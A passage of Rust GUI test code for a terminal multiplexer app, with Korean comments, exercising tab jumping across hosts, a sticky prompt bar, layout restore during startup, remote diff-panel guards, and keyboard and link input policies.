        layout_of(&view, cx).host(studio_pane),
        &HostId::Remote("studio".into())
    );
    assert_eq!(layout_of(&view, cx).tabs().len(), 2);

    // 다른 호스트의 같은 ID는 새 탭으로, 같은 호스트를 다시 고르면 기존 탭으로 간다.
    cx.simulate_keystrokes("cmd-j");
    cx.run_until_parked();
    cx.update(|_, cx| {
        let s = view.read(cx);
        let p = s.jump.as_ref().unwrap().0.read(cx);
        let current = p.matches().filter(|i| i.is_current_tab).collect::<Vec<_>>();
        assert_eq!(current.len(), 1);
        assert_eq!(current[0].host, HostId::Remote("studio".into()));
    });
    cx.simulate_input("laptop");
    cx.simulate_keystrokes("enter");
    cx.run_until_parked();
    let laptop_pane = layout_of(&view, cx).active_tab().focused;
    assert_eq!(
        layout_of(&view, cx).host(laptop_pane),
        &HostId::Remote("laptop".into())
    );
    assert_eq!(layout_of(&view, cx).tabs().len(), 3);
    cx.simulate_keystrokes("cmd-j");
    cx.run_until_parked();
    cx.simulate_input("studio");
    cx.simulate_keystrokes("enter");
    assert_eq!(layout_of(&view, cx).active_tab().focused, studio_pane);
    assert_eq!(layout_of(&view, cx).tabs().len(), 3);

    // 열린 상태에서 받은 스냅샷을 검색하고, 연결이 해제되면 결과에서 뺀다.
    cx.simulate_keystrokes("cmd-j");
    cx.run_until_parked();
    cx.update(|_, cx| {
        let sidebar = view.read(cx).sidebar.clone();
        sidebar.update(cx, |sb, cx| {
            sb.set_remote_snapshot_for_test(
                "studio",
                HostStatus::Connected,
                snapshot("zzfreshzz needle"),
                cx,
            );
        });
    });
    cx.run_until_parked();
    cx.simulate_input("zzfreshzz");
    cx.update(|_, cx| {
        assert_eq!(
            view.read(cx)
                .jump
                .as_ref()
                .unwrap()
                .0
                .read(cx)
                .matches()
                .count(),
            1
        );
    });
    cx.update(|_, cx| {
        let sidebar = view.read(cx).sidebar.clone();
        sidebar.update(cx, |sb, cx| {
            sb.set_remote_snapshot_for_test(
                "studio",
                HostStatus::Disconnected,
                snapshot("zzfreshzz needle"),
                cx,
            );
        });
    });
    cx.run_until_parked();
    cx.update(|_, cx| {
        assert_eq!(
            view.read(cx)
                .jump
                .as_ref()
                .unwrap()
                .0
                .read(cx)
                .matches()
                .count(),
            0
        );
    });
}

#[gpui::test]
fn jump_sessionless_remote_worktree_uses_its_host(cx: &mut TestAppContext) {
    use krill_app_core::hosts::{HostId, HostStatus};
    let (view, cx) = open(cx, state_path("jump-remote-worktree"));
    let remote = HostId::Remote("studio".into());
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.sidebar.update(cx, |sb, cx| {
                sb.set_remote_snapshot_for_test(
                    "studio",
                    HostStatus::Connected,
                    sidebar::Snapshot {
                        sessions: Vec::new(),
                        trees: [("/srv/repo".into(), vec!["/srv/repo/empty".into()])].into(),
                    },
                    cx,
                );
            });
            let entry = s
                .sidebar
                .read(cx)
                .jump_worktrees()
                .into_iter()
                .find(|t| t.host == remote)
                .unwrap();
            s.open_palette_worktree(&entry, cx);
            // Opening a 0-tab remote worktree enters its project-scoped empty workspace cleanly
            // without spawning an unwanted shell PTY; explicit Cmd+T spawns on that remote host.
            assert_eq!(s.layout.focused(), None);
            assert_eq!(s.launch_host, remote);
            assert_eq!(
                s.active_project_workspace_opt(cx),
                Some(workspaces::Workspace {
                    host: remote.clone(),
                    folder: PathBuf::from("/srv/repo/empty"),
                })
            );
            s.new_tab_on_launch_host(cx);
            let pane = s.layout.focused().unwrap();
            assert_eq!(s.layout.host(pane), &remote);
            assert_eq!(s.launch_for(pane).cwd, b"/srv/repo/empty");
        });
    });
}

/// 제안 B + 제안 C: 상단 탭 구조화 호버 카드 및 터미널 패인 상단 고정 프롬프트 바(`Sticky Last Prompt Bar`)가
/// 최신 프롬프트와 누적 턴 수를 표시하고, 클릭 시 최근 프롬프트 타임라인 팝오버와 클립보드 복사가 동작한다.
#[gpui::test]
fn sticky_last_prompt_bar_and_tab_hover_card_render_and_toggle_timeline(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("sticky-prompt-bar"));
    let sid = SessionId(501);
    let pane_id = cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let pane = s.layout.focused().unwrap();
            s.layout.set_session(pane, sid);
            s.sidebar.update(cx, |sb, cx| {
                sb.set_now_unix_ns_for_test(Some(10_000_000_000_000), cx);
                sb.record_local_prompt(sid, "Implement sticky last prompt bar", cx);
                sb.set_now_unix_ns_for_test(Some(10_010_000_000_000), cx);
                sb.record_local_prompt(sid, "Add 5-turn timeline popover and copy button", cx);
                sb.set_now_unix_ns_for_test(Some(10_020_000_000_000), cx);
                sb.record_local_prompt(sid, "ok proceed", cx);
            });
            cx.notify();
            pane
        })
    });
    cx.run_until_parked();
    cx.update(|window, cx| window.draw(cx).clear(cx));

    let pnum = pane_id.get();
    let bar_sel: &'static str = Box::leak(format!("sticky-prompt-bar-{pnum}").into_boxed_str());
    let turn_sel: &'static str = Box::leak(format!("sticky-prompt-turn-{pnum}").into_boxed_str());
    let text_sel: &'static str = Box::leak(format!("sticky-prompt-text-{pnum}").into_boxed_str());
    let copy_sel: &'static str = Box::leak(format!("sticky-prompt-copy-{pnum}").into_boxed_str());
    let pop_sel: &'static str = Box::leak(format!("sticky-prompt-popover-{pnum}").into_boxed_str());
    let item0_sel: &'static str =
        Box::leak(format!("sticky-prompt-turn-item-{pnum}-0").into_boxed_str());
    let item1_sel: &'static str =
        Box::leak(format!("sticky-prompt-turn-item-{pnum}-1").into_boxed_str());
    let close_sel: &'static str =
        Box::leak(format!("sticky-prompt-popover-close-{pnum}").into_boxed_str());

    assert!(
        cx.debug_bounds(bar_sel).is_some(),
        "terminal pane must render sticky prompt bar when session has prompt history"
    );
    assert!(cx.debug_bounds(turn_sel).is_some());
    assert!(cx.debug_bounds(text_sel).is_some());
    assert!(cx.debug_bounds(copy_sel).is_some());
    assert!(cx.debug_bounds(pop_sel).is_none());

    // 1. 상단 탭 호버 시 제안 B 호버 카드가 Turn 3 배지·병합 프롬프트·이전 턴과 함께 뜬다.
    let tab_bounds = cx.debug_bounds("session-tab-0").expect("session-tab-0");
    cx.simulate_mouse_move(tab_bounds.center(), None, Modifiers::default());
    cx.executor().advance_clock(Duration::from_millis(600));
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("tooltip:tab-hover-0").is_some(),
        "hovering session tab must show structured hover card"
    );
    assert!(cx.debug_bounds("tooltip-turn:tab-hover-0:3").is_some());
    assert!(cx.debug_bounds("tooltip-last-prompt:tab-hover-0").is_some());
    assert!(cx.debug_bounds("tooltip-prev-prompt:tab-hover-0").is_some());

    // 2. 상단 고정 바의 복사 버튼 클릭 시 병합된 마지막 프롬프트가 클립보드에 복사된다.
    let copy_bounds = cx.debug_bounds(copy_sel).unwrap();
    cx.simulate_click(copy_bounds.center(), Modifiers::default());
    cx.run_until_parked();
    assert_eq!(
        cx.read_from_clipboard().and_then(|item| item.text()),
        Some("Add 5-turn timeline popover and copy button (→ ok proceed)".into())
    );

    // 3. 상단 고정 바 클릭 시 최근 프롬프트 타임라인 팝오버가 펼쳐지고 닫기 버튼으로 닫힌다.
    let bar_bounds = cx.debug_bounds(bar_sel).unwrap();
    cx.simulate_click(bar_bounds.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(
        cx.debug_bounds(pop_sel).is_some(),
        "clicking sticky prompt bar must open timeline popover"
    );
    assert!(cx.debug_bounds(item0_sel).is_some());
    assert!(cx.debug_bounds(item1_sel).is_some());

    let close_bounds = cx.debug_bounds(close_sel).unwrap();
    cx.simulate_click(close_bounds.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(
        cx.debug_bounds(pop_sel).is_none(),
        "clicking close button must dismiss timeline popover"
    );

    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.toggle_chat_view_with_focus(window, cx);
        });
    });
    cx.run_until_parked();
    cx.update(|window, cx| window.draw(cx).clear(cx));
    assert!(
        cx.debug_bounds("desktop-chat-overlay").is_some(),
        "pane must be in Chat view"
    );

    let bar_bounds = cx.debug_bounds(bar_sel).unwrap();
    cx.simulate_click(bar_bounds.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(
        cx.debug_bounds(pop_sel).is_some(),
        "clicking sticky prompt bar in Chat view must open timeline popover"
    );

    let item1_bounds = cx.debug_bounds(item1_sel).unwrap();
    cx.simulate_click(item1_bounds.center(), Modifiers::default());
    cx.run_until_parked();
    assert_eq!(
        cx.read_from_clipboard().and_then(|item| item.text()),
        Some("Add 5-turn timeline popover and copy button".into()),
        "clicking turn item in Chat view must not be occluded by desktop-chat-overlay"
    );

    let close_bounds = cx.debug_bounds(close_sel).unwrap();
    cx.simulate_click(close_bounds.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(
        cx.debug_bounds(pop_sel).is_none(),
        "clicking close button in Chat view must dismiss timeline popover"
    );
}

/// APP-RUNTIME-004: 저장된 레이아웃을 백그라운드에서 읽는 동안 사용자가 새 탭을 열면, 복원이 끝난 뒤 초기 칸들의
/// `PaneId`는 그대로 유지된 채 저장된 탭 뒤에 붙고, 저장된 탭·분할·세션·호스트 매핑·사용자 제목은 충돌 없는 새
/// `PaneId`로 옮겨 메모리와 디스크 모두 그대로 보존된다(ARCHITECTURE §4.1).
#[gpui::test]
fn new_tab_during_startup_restore_keeps_saved_tabs(cx: &mut TestAppContext) {
    let path = state_path("startup-edit-merge");
    let mut saved = Layout::default();
    let first_pane = saved.focused().unwrap();
    saved.set_session(first_pane, SessionId(7));
    saved.new_tab();
    saved.split(Axis::Horizontal);
    let remote_pane = saved.focused().unwrap();
    saved.set_host(
        remote_pane,
        krill_app_core::hosts::HostId::Remote("box".into()),
    );
    saved.set_tab_title(1, Some("work"));
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    saved.save(&path).unwrap();

    let state_dir = path.parent().map(std::path::Path::to_path_buf);
    cx.update(|cx| {
        gpui_component::init(cx);
        bind_keys(cx);
        krill_app_core::settings::init_at(state_dir, cx);
    });
    let mut early_panes = Vec::new();
    let (view, cx) = cx.add_window_view(|_, cx| {
        let mut shell = Shell::new(Some(path.clone()), cx);
        // 복원 작업이 실행되기 전(같은 프레임)에 Cmd+T와 같은 경로로 새 탭을 연다.
        assert!(shell.layout_loading);
        shell.new_tab_on_launch_host(cx);
        shell.split_active(Axis::Vertical, cx);
        assert_eq!(shell.layout.tabs().len(), 2);
        early_panes = shell.layout.tab_panes(1);
        shell
    });
    cx.run_until_parked();
    view.update(cx, |s, _| s.flush_layout());
    assert!(!cx.update(|_, cx| view.read(cx).layout_loading));
    let layout = layout_of(&view, cx);
    assert_eq!(
        layout.tabs().len(),
        3,
        "saved tabs + the tab opened while loading"
    );
    let restored_tab0 = layout.tab_panes(0);
    assert_eq!(restored_tab0.len(), 1);
    assert_eq!(layout.session(restored_tab0[0]), Some(SessionId(7)));

    let restored_tab1 = layout.tab_panes(1);
    assert_eq!(restored_tab1.len(), 2);
    assert_eq!(layout.tabs()[1].focused, restored_tab1[1]);
    assert_eq!(
        layout.host(restored_tab1[1]),
        &krill_app_core::hosts::HostId::Remote("box".into())
    );
    assert_eq!(layout.tab_title(1), Some("work"));
    assert_eq!(layout.active(), 2, "the tab the user opened stays active");
    let new_panes = layout.tab_panes(2);
    assert_eq!(
        new_panes, early_panes,
        "early panes keep their exact PaneId identity and split"
    );
    assert!(
        new_panes
            .iter()
            .all(|p| !restored_tab0.contains(p) && !restored_tab1.contains(p)),
        "restored saved panes and kept early panes must have disjoint PaneIds"
    );
    let new_pane = layout.active_tab().focused;
    assert!(new_panes.contains(&new_pane));
    assert!(layout.launch(new_pane).is_some());
    assert_eq!(Layout::load(&path).unwrap(), layout);
}

/// APP-RUNTIME-001: Create는 끝났는데(ID 발행) attach를 기다리는 사이 탭을 숨기면 `settled`가 취소돼 레이아웃에
/// ID가 남지 않는다. 다시 보인 칸은 발행된 ID로 같은 세션에 붙어야 하며 두 번째 Create를 보내면 안 된다.
#[gpui::test]
fn reshown_pane_reattaches_published_session_instead_of_creating_again(cx: &mut TestAppContext) {
    let layout = state_path("published-creation-recovery");
    let dir = layout.parent().unwrap().to_path_buf();
    std::fs::create_dir_all(&dir).unwrap();
    let requests = transient_daemon(&dir.join("k.sock"), 0, false);
    let (view, cx) = open(cx, layout);
    let pane = layout_of(&view, cx).active_tab().focused;
    run_pane_against(&view, cx, &dir, 4, |shell| {
        shell
            .live
            .get(&pane)
            .is_some_and(|live| live.pane.session() == Some(SessionId(41)))
    });
    assert_eq!(layout_of(&view, cx).session(pane), Some(SessionId(41)));
    assert_eq!(creates(&requests), 1);

    // 숨긴 뒤 다시 보이는 상태를 재현: Live(와 그 foreground Task)는 사라졌고, 레이아웃에는 ID가 없으며,
    // 백그라운드 Create가 발행한 ID만 Creation에 남아 있다.
    let creation = Arc::new(std::sync::Mutex::new(close::Creation::default()));
    assert!(close::Creation::publish(&creation, SessionId(41)));
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.live.remove(&pane);
            s.layout.clear_session(pane);
            s.creations.insert(pane, Arc::clone(&creation));
            s.sync(cx);
            assert_eq!(
                s.layout.session(pane),
                Some(SessionId(41)),
                "sync must recover the published ID before attaching"
            );
        });
    });
    run_pane_against(&view, cx, &dir, 4, |shell| {
        shell
            .live
            .get(&pane)
            .is_some_and(|live| live.pane.session() == Some(SessionId(41)))
    });
    assert_eq!(
        creates(&requests),
        1,
        "the re-shown pane must attach to the published session, not create another PTY"
    );
    assert_eq!(layout_of(&view, cx).session(pane), Some(SessionId(41)));
    assert_eq!(close::Creation::published(&creation), Some(SessionId(41)));
}

/// APP-F01·F05: 포커스된 탭이 원격 호스트인데 그 호스트의 전송이 없으면(시작 중·호스트 제거) 오른쪽 패널은
/// 같은 절대 경로의 로컬 저장소에 붙지 않는다(파일 탭이 로컬 파일을 읽지 않는다). 전송이 생겨도 원격 모드를
/// 지키고, 로컬 탭으로 돌아오면 이 Mac의 저장소에 붙는다.
#[gpui::test]
fn remote_tab_without_host_target_keeps_diff_panel_off_local_repo(cx: &mut TestAppContext) {
    use std::os::unix::ffi::OsStrExt as _;
    use std::sync::Arc;

    let repo = std::env::temp_dir().join(format!("mk-shell-remote-diff-{}", std::process::id()));
    std::fs::remove_dir_all(&repo).ok();
    std::fs::create_dir_all(&repo).unwrap();
    let git = |args: &[&str]| {
        assert!(
            std::process::Command::new("git")
                .args(args)
                .current_dir(&repo)
                .status()
                .unwrap()
                .success(),
            "git {args:?}"
        );
    };
    git(&["init", "-q"]);
    git(&["config", "user.email", "test@example.com"]);
    git(&["config", "user.name", "Test"]);
    std::fs::write(repo.join("tracked.txt"), "one\n").unwrap();
    git(&["add", "tracked.txt"]);
    git(&["commit", "-q", "-m", "init"]);
    std::fs::write(repo.join("tracked.txt"), "two\n").unwrap();

    let (view, cx) = open(cx, state_path("remote-diff-guard"));
    let host = krill_app_core::hosts::HostId::Remote("studio".into());
    let repo_cwd = repo.as_os_str().as_bytes().to_vec();
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let pane = s.layout.active_tab().focused;
            s.layout.set_host(pane, host.clone());
            let mut launch = s.launch_for(pane);
            launch.cwd = repo_cwd.clone();
            s.layout.set_launch(pane, launch);
            assert!(s.target_for_host(&host).is_none());
            s.sync_diff_workspace(cx);
        });
    });
    cx.run_until_parked();
    let remote =
        |cx: &mut VisualTestContext| cx.update(|_, cx| view.read(cx).diff.read(cx).remote_host());
    let shows_local_file = |cx: &mut VisualTestContext| {
        cx.update(|_, cx| {
            view.read(cx)
                .diff
                .read(cx)
                .explorer_rows()
                .iter()
                .any(|row| row.name == "tracked.txt")
        })
    };
    assert!(
        remote(cx),
        "remote tab without transport must not fall back to the local repo"
    );
    assert!(cx.debug_bounds("diff-tab-files").is_some());
    assert!(!shows_local_file(cx));

    // 데몬이 늦게 붙어도(시작 레이스) 원격 작업공간을 로컬 저장소로 바꾸지 않는다.
    // holder·krilld 경로가 파일이 아니면 `daemon::connect`가 기동 없이 바로 실패한다.
    let paths = krill_proto::daemon::Paths {
        socket: repo.join("krilld.sock"),
        holder: PathBuf::new(),
        krilld: PathBuf::new(),
    };
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            // `connect_daemon_with_paths`는 활성 작업공간이 로컬일 때만 오른쪽 패널을 로컬에 붙인다.
            assert_eq!(s.active_workspace(cx).host, host);
            s.paths = Some(paths);
            s.sync_diff_workspace(cx);
        });
    });
    cx.run_until_parked();
    assert!(remote(cx));

    // 전송이 생기면(실패하는 커넥터라도) 원격 타깃으로 잇되 원격 모드는 유지한다.
    let target = krill_hosts::HostTarget::remote_with_connector(
        "studio",
        PathBuf::from("/unused"),
        krill_hosts::RemoteConnector::new(
            || Err(std::io::ErrorKind::NotConnected.into()),
            |_, _| {},
        )
        .with_lifetime(Arc::new(()), || true),
    );
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.host_targets.insert(host.clone(), target);
            s.sync_diff_workspace(cx);
        });
    });
    cx.run_until_parked();
    assert!(remote(cx));
    assert!(!shows_local_file(cx));

    // 호스트가 제거되면 다시 전송 없는 원격: 여전히 로컬에 붙지 않는다.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.host_targets.clear();
            s.sync_diff_workspace(cx);
        });
    });
    cx.run_until_parked();
    assert!(remote(cx));
    assert!(!shows_local_file(cx));

    // 로컬 탭으로 돌아오면 이 Mac의 저장소에 붙는다.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let pane = s.layout.active_tab().focused;
            s.layout
                .set_host(pane, krill_app_core::hosts::HostId::Local);
            s.sync_diff_workspace(cx);
        });
    });
    cx.run_until_parked();
    assert!(!remote(cx));
    std::fs::remove_dir_all(&repo).ok();
}

/// APP-RUNTIME-004: `layout_loading` 중 시작한 탭 이름 변경(`tab_rename`), 고정 탭 닫기 확인(`confirm_close_tab`),
/// 우클릭 메뉴(`tab_context_menu`), 실행 중 탭 닫기 확인(`pending_running_close`)이 `restore_layout` 뒤에도
/// 복원된 저장본 탭(0, 1)을 잘못 건드리지 않고 원래 초기 탭으로 정확히 이어진다.
#[gpui::test]
fn startup_tab_rename_and_close_dialogs_target_kept_early_tabs_after_restore(
    cx: &mut TestAppContext,
) {
    let path = state_path("startup-tab-ui-remap");
    let mut saved = Layout::default();
    let s0 = saved.focused().unwrap();
    saved.set_session(s0, SessionId(7));
    saved.set_tab_title(0, Some("saved-zero"));
    saved.new_tab();
    let s1 = saved.focused().unwrap();
    saved.set_session(s1, SessionId(8));
    saved.set_tab_title(1, Some("saved-one"));
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    saved.save(&path).unwrap();

    let state_dir = path.parent().map(std::path::Path::to_path_buf);
    cx.update(|cx| {
        gpui_component::init(cx);
        bind_keys(cx);
        krill_app_core::settings::init_at(state_dir, cx);
    });
    let (release, gate) = tokio::sync::oneshot::channel();
    let (view, cx) = cx.add_window_view(|window, cx| {
        window.activate_window();
        let shell = Shell::new_with_restore_gate(Some(path.clone()), gate, cx);
        assert!(shell.layout_loading);
        shell
    });

    let (pane_pinned, pane_renamed, pane_running) = cx.update(|window, cx| {
        view.update(cx, |shell, cx| {
            assert!(shell.layout_loading);
            shell.new_tab_on_launch_host(cx); // index 1
            let p1 = shell.layout.focused().unwrap();
            assert!(shell.layout.toggle_pin_tab(1));

            shell.new_tab_on_launch_host(cx); // index 2
            let p2 = shell.layout.focused().unwrap();

            shell.new_tab_on_launch_host(cx); // index 3
            let p3 = shell.layout.focused().unwrap();

            shell.request_close_tab(1, cx);
            assert_eq!(shell.confirm_close_tab, Some(p1));

            shell.begin_tab_rename(2, window, cx);
            shell
                .tab_rename
                .as_ref()
                .unwrap()
                .input
                .update(cx, |input, cx| {
                    input.set_value("early-renamed", window, cx);
                });
            shell.open_tab_context_menu(1, point(px(12.), px(16.)), cx);
            shell.pending_running_close = Some((PendingRunningClose::Tab(p3), false));
            (p1, p2, p3)
        })
    });
    cx.run_until_parked();

    // 이제 저장된 2개 탭(0, 1)이 복원되며 초기 탭 [1, 2, 3]은 [2, 3, 4]로 배치된다.
    release.send(()).unwrap();
    cx.run_until_parked();

    view.read_with(cx, |shell, _| {
        assert!(!shell.layout_loading);
        assert_eq!(shell.layout.tabs().len(), 5);
        assert_eq!(shell.confirm_close_tab, Some(pane_pinned));
        assert_eq!(shell.layout.tab_of_pane(pane_pinned), Some(2));
        assert_eq!(
            shell.tab_context_menu,
            Some((pane_pinned, point(px(12.), px(16.))))
        );
        assert_eq!(
            shell.pending_running_close,
            Some((PendingRunningClose::Tab(pane_running), false))
        );
        assert_eq!(shell.layout.tab_of_pane(pane_running), Some(4));
        assert_eq!(
            shell.tab_rename.as_ref().map(|r| r.pane),
            Some(pane_renamed)
        );
    });

    // 실행 중 닫기 확인(index 4 = pane_running)과 고정 탭 닫기 확인(index 2 = pane_pinned)을 차례로 실행하고,
    // 모달 포커스 복원이 끝난 뒤 탭 이름 인라인 입력에 포커스를 두고 Enter로 확정한다.
    view.update(cx, |shell, cx| {
        shell.tab_context_menu = None;
        shell.confirm_running_close(cx);
        shell.confirm_close_pinned_tab(cx);
    });
    cx.run_until_parked();
    cx.update(|window, cx| {
        view.update(cx, |shell, cx| {
            shell
                .tab_rename
                .as_ref()
                .unwrap()
                .input
                .update(cx, |input, cx| input.focus(window, cx));
        });
    });
    cx.run_until_parked();
    cx.simulate_keystrokes("enter");
    cx.run_until_parked();

    let final_layout = layout_of(&view, cx);
    assert_eq!(final_layout.tabs().len(), 3);
    assert_eq!(final_layout.tab_title(0), Some("saved-zero"));
    assert_eq!(final_layout.tab_title(1), Some("saved-one"));
    assert_eq!(final_layout.tab_title(2), Some("early-renamed"));
    assert!(final_layout.pane_exists(pane_renamed));
    assert!(!final_layout.pane_exists(pane_pinned));
    assert!(!final_layout.pane_exists(pane_running));
    assert_eq!(
        final_layout.session(final_layout.tab_panes(0)[0]),
        Some(SessionId(7))
    );
    assert_eq!(
        final_layout.session(final_layout.tab_panes(1)[0]),
        Some(SessionId(8))
    );
}

#[gpui::test]
fn input_policy_altgr_prefers_text_and_does_not_leak_kitty_release(cx: &mut TestAppContext) {
    use krill_proto::screen::Msg as _;
    use krill_proto::term_modes::{Modes, TERM_MODES};
    use std::io::Read as _;
    let (view, cx) = open(cx, state_path("input-policy-altgr"));
    let (ours, mut peer) = UnixStream::pair().unwrap();
    let pane = layout_of(&view, cx).focused().unwrap();
    cx.update(|_, cx| {
        cx.bind_keys([KeyBinding::new("ctrl-alt-t", NewTab, Some(KEY_CONTEXT))]);
        view.update(cx, |shell, cx| {
            shell.attach_test(pane, SessionId(678), ours, cx);
        });
    });
    for kitty in [0, 31] {
        view.update(cx, |shell, cx| {
            shell.on_frame(
                pane,
                TERM_MODES,
                &postcard::to_stdvec(&Modes { kitty, flags: 0 }).unwrap(),
                cx,
            );
        });
        cx.run_until_parked();
        let before = layout_of(&view, cx).tabs().len();
        let mut keystroke = gpui::Keystroke::parse("ctrl-alt-t").unwrap();
        keystroke.key_char = Some("þ".into());
        cx.simulate_event(gpui::KeyDownEvent {
            keystroke: keystroke.clone(),
            is_held: false,
            prefer_character_input: true,
        });
        cx.simulate_event(gpui::KeyUpEvent { keystroke });
        cx.run_until_parked();
        assert_eq!(
            layout_of(&view, cx).tabs().len(),
            before,
            "AltGr text must bypass the app binding"
        );
        peer.set_nonblocking(true).unwrap();
        assert!(
            peer.read(&mut [0; 64]).is_err(),
            "AltGr must not leak Ctrl+Alt or release bytes"
        );
        cx.simulate_input("þ");
        cx.run_until_parked();
        peer.set_nonblocking(false).unwrap();
        peer.set_read_timeout(Some(Duration::from_secs(2))).unwrap();
        let (kind, body) = ipc::read_frame(&mut peer).unwrap().unwrap();
        let input = krill_proto::input::Input::decode(kind, &body).unwrap();
        assert_eq!(
            input.bytes,
            keys::tui::text("þ".as_bytes(), Modes { kitty, flags: 0 })
        );
    }
    let before = layout_of(&view, cx).tabs().len();
    cx.simulate_event(gpui::KeyDownEvent {
        keystroke: gpui::Keystroke::parse("ctrl-alt-t").unwrap(),
        is_held: false,
        prefer_character_input: false,
    });
    cx.run_until_parked();
    assert_eq!(
        layout_of(&view, cx).tabs().len(),
        before + 1,
        "a real Ctrl+Alt shortcut remains available"
    );
}

#[gpui::test]
fn input_policy_tab_workspace_indices_and_effective_menu_hints(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("input-policy-hints"));
    cx.update(|window, cx| {
        let bindings = cx.key_bindings();
        let bindings = bindings.borrow();
        for index in 1..=9 {
            let workspace = if cfg!(target_os = "macos") {
                format!("cmd-{index}")
            } else {
                format!("ctrl-{index}")
            };
            let workspace = gpui::Keystroke::parse(&workspace).unwrap();
            let tab = gpui::Keystroke::parse(&keys::tab_index_key(index)).unwrap();
            assert_ne!(workspace, tab);
            let index_bindings: Vec<_> = bindings
                .bindings()
                .filter(|binding| {
                    binding.match_keystrokes(std::slice::from_ref(&workspace)) == Some(false)
                })
                .collect();
            assert!(
                index_bindings
                    .iter()
                    .any(|b| b.action().name().contains("ActivateWorkspace"))
            );
            assert!(
                !index_bindings
                    .iter()
                    .any(|b| b.action().name().contains("ActivateTab"))
            );
        }
        assert!(keys::shortcut_label(window, &CloseTab).is_some());
        assert!(keys::shortcut_label(window, &Jump).is_some());
    });
    cx.update(|_, cx| {
        cx.clear_key_bindings();
        cx.bind_keys([
            KeyBinding::new("ctrl-f8", CloseTab, Some(KEY_CONTEXT)),
            KeyBinding::new("ctrl-f9", Jump, Some(KEY_CONTEXT)),
        ]);
        view.update(cx, |_, cx| cx.notify());
    });
    cx.run_until_parked();
    cx.update(|window, _| {
        let format = |key| gpui::Keystroke::parse(key).unwrap().to_string();
        assert_eq!(
            keys::shortcut_label(window, &CloseTab).unwrap(),
            format("ctrl-f8")
        );
        assert_eq!(
            keys::shortcut_label(window, &Jump).unwrap(),
            format("ctrl-f9")
        );
    });
    cx.update(|_, cx| {
        cx.clear_key_bindings();
        view.update(cx, |_, cx| cx.notify());
    });
    cx.run_until_parked();
    cx.update(|window, _| {
        assert!(keys::shortcut_label(window, &CloseTab).is_none());
        assert!(keys::shortcut_label(window, &Jump).is_none());
    });
}

#[gpui::test]
fn input_policy_link_modifier_drives_tui_hover_modifiers_and_direct_click(cx: &mut TestAppContext) {
    use krill_proto::screen::{Link as ScreenLink, Op, Revision, Seq, encode_update};
    use krill_proto::term_modes::{Modes, TERM_MODES};
    let (view, cx) = open(cx, state_path("input-link-modifier"));
    let pane = layout_of(&view, cx).focused().unwrap();
    let (ours, _peer) = UnixStream::pair().unwrap();
    view.update(cx, |shell, cx| {
        shell.attach_test(pane, SessionId(911), ours, cx);
        shell.on_frame(
            pane,
            TERM_MODES,
            &postcard::to_stdvec(&Modes {
                kitty: 0,
                flags: Modes::MOUSE_CLICK | Modes::SGR_MOUSE,
            })
            .unwrap(),
            cx,
        );
        for frame in encode_update(
            Revision(1),
            Seq(0),
            vec![
                Op::Reset { cols: 20, lines: 4 },
                Op::Links {
                    line: 0,
                    links: vec![ScreenLink {
                        column: 0,
                        cols: 4,
                        uri: "https://example.test/input".into(),
                    }],
                },
            ],
        )
        .unwrap()
        {
            let (kind, body) = ipc::read_frame(&mut frame.as_slice()).unwrap().unwrap();
            shell.on_frame(pane, kind, &body, cx);
        }
    });
    cx.run_until_parked();
    let (bounds, cell) = view.read_with(cx, |shell, _| shell.live[&pane].painted.get());
    let position = point(
        bounds.origin.x + cell.width / 2.,
        bounds.origin.y + cell.height / 2.,
    );
    let hover =
        |cx: &mut VisualTestContext| view.read_with(cx, |shell, _| shell.files.hover.is_some());
    let modifier = if cfg!(target_os = "macos") {
        Modifiers {
            platform: true,
            ..Default::default()
        }
    } else {
        Modifiers {
            control: true,
            ..Default::default()
        }
    };
    let wrong = if cfg!(target_os = "macos") {
        Modifiers {
            control: true,
            ..Default::default()
        }
    } else {
        Modifiers {
            platform: true,
            ..Default::default()
        }
    };
    cx.simulate_mouse_move(position, None, wrong);
    cx.run_until_parked();
    assert!(!hover(cx));
    cx.simulate_mouse_move(position, None, modifier);
    cx.run_until_parked();
    assert!(hover(cx), "mouse-move must use the platform link modifier");
    cx.simulate_modifiers_change(Modifiers::default());
    cx.run_until_parked();
    assert!(!hover(cx));
    cx.simulate_modifiers_change(modifier);
    cx.run_until_parked();
    assert!(hover(cx), "modifier changes must use the same gesture");
    assert_eq!(cx.opened_url(), None);
    cx.simulate_click(position, modifier);
    cx.run_until_parked();
    assert_eq!(
        cx.opened_url().as_deref(),
        Some("https://example.test/input")
    );
}

#[gpui::test]
fn tab_menu_keyboard_down_enter_activates_first_item(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("tab-menu-keyboard"));
    cx.run_until_parked();
    let tab = cx.debug_bounds("session-tab-0").unwrap().center();
    cx.simulate_mouse_down(tab, MouseButton::Right, Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("tab-context-menu").is_some());
    cx.simulate_keystrokes("down");
    cx.run_until_parked();
    cx.update(|window, cx| {
        assert!(
            !view.read(cx).tab_menu_focus.is_focused(window),
            "Down must leave the container and focus a menu item"
        );
    });
    cx.simulate_keystrokes("enter");
    cx.simulate_event(gpui::KeyUpEvent {
        keystroke: gpui::Keystroke::parse("enter").unwrap(),
    });
    cx.run_until_parked();
    assert!(layout_of(&view, cx).is_tab_pinned(0));
    assert!(cx.debug_bounds("tab-context-menu").is_none());
}

#[gpui::test]
fn ports_keep_same_session_and_url_on_different_hosts(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("ports-host-identity"));
    cx.simulate_keystrokes("cmd-t");
    cx.run_until_parked();
    view.update(cx, |s, cx| {
        let panes = s
            .layout
            .tabs()
            .iter()
